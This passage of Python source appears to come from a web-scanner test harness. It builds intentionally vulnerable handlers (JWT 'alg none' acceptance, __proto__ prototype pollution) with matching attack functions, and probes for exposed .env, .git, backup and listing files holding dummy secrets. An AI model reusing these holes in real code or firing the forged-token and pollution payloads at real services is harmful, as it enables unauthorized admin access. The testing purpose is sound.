        accepted = hmac.compare_digest(signature, expected) if header.get("alg") == "HS256" else (
            not safe and str(header.get("alg", "")).lower() == "none")
        if not accepted:
            return json_reply({"error": "invalid token"}, status=401)
        return json_reply({"sub": claims.get("sub"), "role": claims.get("role")})
    return handler


def _jwt_attack(probe, case):
    forged = f"{_b64({'alg': 'none', 'typ': 'JWT'})}.{_b64({'sub': 'root', 'role': 'admin'})}."
    response = probe.send(case, {}, headers=(("Authorization", f"Bearer {forged}"),))
    return '"role": "admin"' in response.body


variant("jwt-none", "alg-none", "header", [P("Authorization", "Bearer @JWT@")], _jwt, _jwt_attack,
        "An API accepts a token whose header says alg none.", extras=False)


def _merge(ctx, case, safe):
    defaults = ctx.state.setdefault(case.id, {})

    def merge(target, source, depth=0):
        for key, value in source.items():
            if key in ("__proto__", "constructor", "prototype"):
                if not safe and isinstance(value, dict):
                    defaults.update(value)
                continue
            if isinstance(value, dict) and depth < 5:
                merge(target.setdefault(key, {}), value, depth + 1)
            else:
                target[key] = value

    def handler(request):
        settings = {}
        merge(settings, request.json if isinstance(request.json, dict) else {})
        return json_reply({"settings": settings, "isAdmin": bool(defaults.get("isAdmin", False))})
    return handler


def _pollution_attack(probe, case):
    probe.send_body(case, json.dumps({"__proto__": {"isAdmin": True}}))
    polluted = '"isAdmin": true' in probe.send(case, {}).body
    probe.send_body(case, json.dumps({"__proto__": {"isAdmin": False}}))
    return polluted


variant("prototype-pollution", "settings-merge", "json", [P("theme", "dark")], _merge, _pollution_attack,
        "A settings API deep-merges the body, so __proto__ changes every object's defaults.")


# ==== Files a scanner asks for ========================================================================

# A file of a type the server does not know: the legacy host serves it as its web server would.
UNKNOWN_TYPE = "@UNKNOWN@"
PROBE_FILES = {
    # variant: (files under the folder: path -> (content type, content), where an alert for it belongs)
    "dotenv": ({".env": (UNKNOWN_TYPE, "APP_ENV=production\nAPP_KEY=base64:Zm9vYmFyYmF6\nDB_HOST=db.internal\n"
                                       "DB_PASSWORD=Tr0ub4dor&3\nSTRIPE_SECRET=sk_live_51Hx\n")}, (".env",)),
    "git": ({".git/config": (UNKNOWN_TYPE, "[core]\n\trepositoryformatversion = 0\n\tbare = false\n[remote \"origin\"]\n"
                                           "\turl = git@github.com:acme/portal.git\n"),
             ".git/HEAD": (UNKNOWN_TYPE, "ref: refs/heads/main\n")}, (".git",)),
    "htaccess": ({".htaccess": (UNKNOWN_TYPE, "RewriteEngine On\nAuthType Basic\nAuthName \"Staff\"\n"
                                              "AuthUserFile /var/www/.htpasswd\nRequire valid-user\n")}, (".htaccess",)),
    "actuator": ({"actuator/health": ("application/vnd.spring-boot.actuator.v3+json",
                                      '{"status":"UP","components":{"db":{"status":"UP"}}}'),
                  "actuator/env": ("application/vnd.spring-boot.actuator.v3+json",
                                   '{"activeProfiles":["prod"],"propertySources":[]}')}, ("actuator",)),
    "elmah": ({"elmah.axd": (HTML, "<html><head><title>Error log for /LM/W3SVC/1/ROOT on WEB01</title></head><body>"
                                   "<h1>Error Log for <span>ROOT on WEB01</span></h1></body></html>")}, ("elmah.axd",)),
    "trace-axd": ({"trace.axd": (HTML, "<html><head><title>Application Trace</title></head><body><h1>Application Trace"
                                       "</h1><p>Requests to this Application</p></body></html>")}, ("trace.axd",)),
    "ds-store": ({".DS_Store": (UNKNOWN_TYPE, b"\x00\x00\x00\x01Bud1\x00\x00\x10\x00")}, (".DS_Store",)),
    "web-inf": ({"WEB-INF/web.xml": ("application/xml", '<?xml version="1.0"?><web-app><servlet><servlet-name>main'
                                                        "</servlet-name><servlet-class>com.acme.Main</servlet-class>"
                                                        "</servlet></web-app>"),
                 "WEB-INF/classes/com/acme/Main.class": ("application/java-vm", b"\xca\xfe\xba\xbe\x00\x00\x00\x34"
                                                                                b"com/acme/Main")},
                ("WEB-INF",)),
}
_SIGNATURES = {"dotenv": "APP_KEY=", "git": "[core]", "htaccess": "RewriteEngine", "actuator": '"status":"UP"',
               "elmah": "Error Log for", "trace-axd": "Application Trace", "ds-store": "Bud1",
               "web-inf": "<web-app>"}


def _file_attack(name):
    def attack(probe, case):
        first = next(iter(PROBE_FILES[name][0]))
        response = probe.get(case.path + first, host=case.host)
        return response.status == 200 and _SIGNATURES[name] in response.body
    return attack


for _name in PROBE_FILES:
    variant("sensitive-file", _name, "probe", [], None, _file_attack(_name),
            f"A deployment left {', '.join(PROBE_FILES[_name][0])} readable.", probe=tuple(PROBE_FILES[_name][0].items()))

# The page each backup variant copies, and the suffix of its copy.
BACKUPS = {"bak": ("config.php", ".bak"), "tilde": ("settings.php", "~"), "old": ("database.php", ".old")}


def _backup_attack(probe, case):
    page_name, suffix = BACKUPS[case.variant]
    return "DB_PASSWORD" in probe.get(case.alert_prefixes[0] + suffix, host=case.host).body


for _name, (_page, _suffix) in BACKUPS.items():
    variant("backup-file", _name, "probe", [], None, _backup_attack,
            f"An editor or deploy script left {_page}{_suffix} next to {_page}.",
            probe=((_page + _suffix, ("text/plain", "<?php\n$DB_HOST = 'db.internal';\n$DB_PASSWORD = 'Tr0ub4dor&3';\n")),))
LISTINGS = {
    "apache": ('<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN"><html><head><title>Index of {d}</title></head>'
               '<body><h1>Index of {d}</h1><table><tr><th>Name</th><th>Last modified</th><th>Size</th></tr><tr><td>'
               '<a href="../">Parent Directory</a></td></tr><tr><td><a href="invoice-2041.pdf">invoice-2041.pdf</a>'
               '</td><td>2026-12-01 10:00</td><td>48K</td></tr></table></body></html>'),
    "nginx": ('<html><head><title>Index of {d}</title></head><body><h1>Index of {d}</h1><hr><pre><a href="../">../</a>\n'
              '<a href="backup-2026-11.tar.gz">backup-2026-11.tar.gz</a>   30-Nov-2026 23:00   18342112\n</pre><hr>'
              '</body></html>'),
}


def _listing_attack(probe, case):
    return "Index of /" in probe.get(case.path, host=case.host).body


for _name in LISTINGS:
    variant("directory-listing", _name, "probe", [], None, _listing_attack,
            f"A folder is served as an {_name} directory listing.")
